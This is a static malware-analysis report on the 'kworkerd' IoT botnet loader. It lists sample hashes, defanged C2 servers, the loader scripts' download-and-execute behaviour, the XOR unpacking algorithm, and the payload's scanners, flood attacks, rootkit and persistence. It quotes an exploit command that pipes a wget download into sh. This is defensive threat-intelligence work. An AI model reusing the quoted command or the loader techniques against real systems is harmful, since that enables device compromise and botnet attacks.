# 48 — HTTP: multi-architecture "kworkerd" loader

Static analysis only (2026-12-19): no sample was executed and no server was contacted.

## Samples

| File | Size | SHA-256 |
|---|---:|---|
| `573ef7cb6fe19705_http_xoew.sh` | 2454 B | `573ef7cb6fe197058c3c838f2c332c6e3fb51ef3ceebfc476f0d7d0682e3dff3` |
| `fc379b70bd305078_http_assets` | 1794 B | `fc379b70bd305078d74114e73db5cbb9e30fec7eaff2f1059e5849f4d0c18fbd` |
| `8abb2383d8799f9a_http_kworkerd-rcu` | 590832 B | `8abb2383d8799f9a90f17f457d974689211f6dcf4dacfdd61eba38b327891721` |

## `xoew.sh`

Picks `kworkerd-<suffisso>` based on `uname -m` (15 variants, with endianness detection for MIPS), looks for a writable directory (`/dev/shm`, `/tmp`, `/var/system`, `/mnt`, `/var/tmp`, `/run`, `/dev`), downloads the file as `.kworkerd-*` with `wget` or `curl` from `hxxp://torrents[.]st[.]narxz[.]dpdns[.]org:43963/assets`, launches it and **deletes itself**. A comment in the script ("Always re-download — if persistence triggered, the bot is dead") indicates that binary-side persistence also exists.

## `assets` (1,794 B)

The Apache index of the server's `/assets/` directory, dated 2026-12-19 11:33: it lists the 14 builds (from 134 KB to 591 KB). We captured only `kworkerd-rcu` (MIPS little/big endian according to the script).

## `kworkerd-rcu` (590,832 B)

Static **little-endian** MIPS ELF (corrected on 2026-12-22 with `file`; previously reported as big endian), **packed** (entropy 8.0, no UPX magic). It is not UPX: the payload was later **decrypted** (see "Update 2026-12-22"). Visible strings: `/var/tmp`, `/dev/shm`, `GCC 3.3.2 / 4.1.2`.

## IOC

`torrents[.]st[.]narxz[.]dpdns[.]org:43963`, file `.kworkerd-*`.

## Limiti

Function of the binary (DDoS, miner, proxy) **not determined**.

## Variants 2026-12-20 / 21 (new server)

| File | Size | SHA-256 |
|---|---:|---|
| `fbc9bf5cc173929b_http_xwe.sh` | 2440 B | `fbc9bf5cc173929b3a34a242be2f82f34f8ca1cf048c51c4b24e879acc22ba4a` |
| `acc746f7fc1be6df_http_kworkerd-rcu` | 626384 B | `acc746f7fc1be6df887be92568df6a00a306da356d19cb531e48eeab94049720` |
| `ffa6a604094ca727_http_kworkerd-rcu` | 635792 B | `ffa6a604094ca727ecb54f07c258816a69c1e5b0669a9db5a2c6f55f2bb1579e` |
| `0c0c2c33de5b00a2_http_kworkerd-rcu` | 637904 B | `0c0c2c33de5b00a2b6ffc3485800551e3436f7d82e7d53bc519ae37a73225386` |
| `a7653e5da212a50e_http_filter` | 1794 B | `a7653e5da212a50ed63c455171995492c7d46fd1fc9e800e01b7d214fb37e6c0` |
| `15cb1938cfd591c8_http_filter` | 1794 B | `15cb1938cfd591c8f55352557394a851a33ac1eea063922e2c9a341014f15529` |
| `b6a7bbfe239df451_http_filter` | 1794 B | `b6a7bbfe239df4516926d2766dce1c00a7b207210bb64f60a9f894cb57c3e4de` |

- **`xwe.sh`** (2,440 B): same loader as `xoew.sh` but with server **`78[.]154[.]103[.]33:14296`**, path `/filter` and a wider list of builds (`kworkerd`, `-cgroup`, `-events`, `-irq`, `-irq-bal`, `-softirq`, `-blkcg`, `-rcu`, `-netns`, `-netns-rt`, `-writeback`, `-crypto`, `-scsi`, `-mm`; it also detects MIPS endianness with `od`).
- **`filter`** (1,794 B, three copies): HTML indexes of the server's `/filter/` (2026-12-20 11:26, 17:39 and 2026-12-21 03:14): file sizes change with every recompilation (`kworkerd` 155,680 → 157,092 → 157,084 B), which indicates ongoing development.
- **`kworkerd-rcu`** (three MIPS builds: 626,384, 635,792 and 637,904 B): static, **packed** MIPS ELF binaries (entropy ≥ 7.99); `upx -d` does not recognize them because the packer is custom. Decrypted on 2026-12-22 (see the update at the bottom).

IOC: `78[.]154[.]103[.]33:14296`.

## Update 2026-12-22: decrypted payload, new build and scanner
Static analysis only (2026-12-22): no sample was executed and no server was contacted.

| File | Size | SHA-256 |
|---|---:|---|
| `475d6c7039314b8d_http_kworkerd-rcu` | 678500 B | `475d6c7039314b8dc8a4a29c5385e5f2eadeb7860e954f05a5bcaf6948bb98eb` |
| `0709b61780b97d23_http_filter` | 1794 B | `0709b61780b97d23ddeb043a31db37fe92a9d06aca4855c76eb65bc5515e958d` |

**Correction.** Above, the three `kworkerd-rcu` builds are described as packed and not analyzable: the packer is not UPX but a **custom XOR stub** (about 7 KB of MIPS code), and the payload can be decrypted statically.

**Algorithm** (from stub `FUN_00400304`, reproduced in `script/unpack_kworkerd.py`): 32-byte key `key[k] = byte[0x1b98+k] XOR byte[0x1bb8+k]`; for the payload (starting at `0x2034` or `0x1c14`, depending on the build) `p[i] ^= ((i>>8)&0xff) ^ (i&0xff) ^ key[i mod 32]`. At runtime the stub writes the result to a file (permissions `0700`) in `/var/tmp` or `/dev/shm` and executes it (`fork` + `exec`). **No sample was executed:** we only reproduced the computation.

| Packed build (16 hex) | Decrypted payload | Payload SHA-256 |
|---|---:|---|
| `0c0c2c33de5b00a2` | 627832 B | `2af2f14a53b78f6691449703933dfe5a1fc9c25745a109e505a032d266526b62` |
| `475d6c7039314b8d` | 668420 B | `f32c1e499ad58a6638bd13853b8ad80754f1718acc2c15fed59e7fcc9f36fa15` |
| `8abb2383d8799f9a` | 581816 B | `2f58609f1ffe74e01ca63803d66f8205dba8768b66345b91b0ea734449737aec` |
| `acc746f7fc1be6df` | 616300 B | `4e6469a22ecb0899fb9fe351063b275291aadeb185bacb3c36352d2a003d5430` |
| `ffa6a604094ca727` | 626776 B | `67fa61eadab6e0ecbee23e180e90cee2e2845e03761289b7e7105f8a8cf985bd` |

All five payloads are static, stripped little-endian MIPS ELF binaries. Kept locally only (`chmod 400`), **not published**.

**Payload contents** (from strings, after finding the XOR keys `0x44` and `0x1b`; selection kept in a local file, not published):

- embedded download script with `FETCH_URL="http://78[.]154[.]103[.]33:14296/xwe.sh"` that derives the `…/filter/` directory and downloads the right build (same server as `xwe.sh` above);
- **scanner** with these names: `dlink`, `gpon80`, `gpon443`, `hnap`, `huawei`, `jaws`, `realtek`, `thinkphp`, `tr064`, `zyxel`;
- attack methods: `ackflood`, `ackrnd`, `dnsflood` (other names not recovered);
- userland rootkit via `LD_PRELOAD` with `libproc.so` and the variables `RK_FILES`, `RK_PORTS`, `RK_PID` (hides files, ports and PIDs);
- persistence in many places: `cron.d`, crontab, `systemd` units with `.path`/`.timer`, `procd` (OpenWrt), `inetd.conf`, `udev` rules, `profile.d`, startup scripts with `nvram` and `bootcmd`, writes to `/dev/watchdog`;
- detection of SSH honeypots (`HonSSH`, banners `SSH-2.0-CISCO_WLC`, `SSH-2.0-Go`, `russh_`) and SSDP (`M-SEARCH`, `239.255.255.250:1900`);
- list of real-browser `User-Agent` strings used for HTTP requests.

The same scanner names appear in the ARM bot in folder 56: possibly shared code or kit (not proven).

**Generations.** Four payloads out of five (`0c0c2c33…`, `acc746f7…`, `ffa6a604…`, `475d6c70…`) have the scanners and attack methods listed above. The oldest (`8abb2383…`, 19 December) contains among the searched strings only `tcpflood` and no scanner names, plus many long hexadecimal strings (probably encrypted tables): it is an earlier version of the bot, without the scanning module.

**New build captured:** `475d6c70…` (678,500 B), the largest so far; the server now publishes 14 files in `/filter/` (index `0709b617…`, 22 December 2026), with `kworkerd-rcu` at 678,500 B (previously 590,832 B on 19 December).

**Decompilation.** `decompiled/kworkerd_payload_475d.c.xz` contains the 1,110 functions of the payload (static libc included; without symbols it was not possible to separate the application code) and `…indice_funzioni.tsv` the list. The strings are obfuscated with single-key XOR: in the `.c` they appear as constants.

**Additional IOC:** none new (the server `78[.]154[.]103[.]33:14296` was already known).

## Update 2026-12-26: new payload server `78[.]154[.]103[.]9:13751`

Static analysis only (2026-12-28): no sample was executed and no server was contacted.

| File | Size | SHA-256 |
|---|---:|---|
| `65391f2332d27777_http_kworkerd-rcu` | 708804 B | `65391f2332d27777d60a9ee3c4de4d179504d29953e9de7401b667eb0f7a8c88` |
| `eb791b3d3b4508b5_http_panel.sh` | 2436 B | `eb791b3d3b4508b556c8bb0b01e9387cf0a7e00c4a8bd26c259453a13bd71be2` |
| `1edeb2329f5763d4_http_dns` | 1900 B | `1edeb2329f5763d4728676b825277a5cc15154b770c88f4c373419951577631c` |

- **`http_panel.sh`** (2,436 B): installer with `SRV="http://78[.]154[.]103[.]9:13751/dns"`; picks the build name from `uname -m` (`kworkerd` x86-64, `-cgroup` i486, `-events` x86, `-irq` ARMv4, `-irq-bal` ARMv5, `-softirq` ARMv6, `-blkcg` ARMv7/AArch64, `-rcu` MIPS little endian, `-netns`/`-netns-rt` MIPS big endian, `-writeback` PowerPC, `-crypto` SH4, `-scsi` m68k, `-mm` SPARC), always re-downloads it (comment: "if persistence triggers, the bot is dead"), saves it hidden (`.<nome>`) in `/dev/shm`, `/tmp`, `/var/system`, `/mnt`, `/var/tmp`, `/run` or `/dev`, executes it and deletes the script.
- **`http_dns`** (1,900 B): directory index of the server (`/dns/`, open) with the 14 builds and their sizes (2026-12-25 14:25–14:26): `kworkerd` 168,564, `-blkcg` 476,620, `-cgroup` 152,668, `-crypto` 428,696, `-events` 155,760, `-irq` 489,956, `-irq-bal` 486,148, `-mm` 488,520, `-netns` 703,748, `-netns-rt` 666,852, `-rcu` 708,804, `-scsi` 470,660, `-softirq` 502,440, `-writeback` 477,892 bytes.
- **`65391f23…_http_kworkerd-rcu`** (708,804 B, MIPS little endian): same XOR packer as the other builds (payload at `0x2034`, 698,720 B), decrypted payload `8fc279b61de8ae74…` (static MIPS32 LE ELF, (local file, not published), local only). With XOR `0xd4`, `http://78[.]154[.]103[.]9:13751/panel.sh` appears; the `hnap` and `zyxel` scanners and the `ackflood`, `dnsflood`, `tcpflood` floods are present as in the earlier builds; the payload also contains the **UPnP `AddPortMapping`** exploit (description "syncthing") with command `cd /var; rm -rf nig; wget %s -O- | sh` — the same Realtek vector already seen in YBot (folder 56).
- The folder's previous server (`78[.]154[.]103[.]33:14296`, script `xwe.sh`) is replaced by this host in the same `/24` subnet.

Decompiled: `decompiled/kworkerd_payload_65391f.c.xz` (1,171 functions, including those of the static libc) and its index.

IOC: `78[.]154[.]103[.]9:13751`, paths `/dns/kworkerd*`, `/panel.sh`.
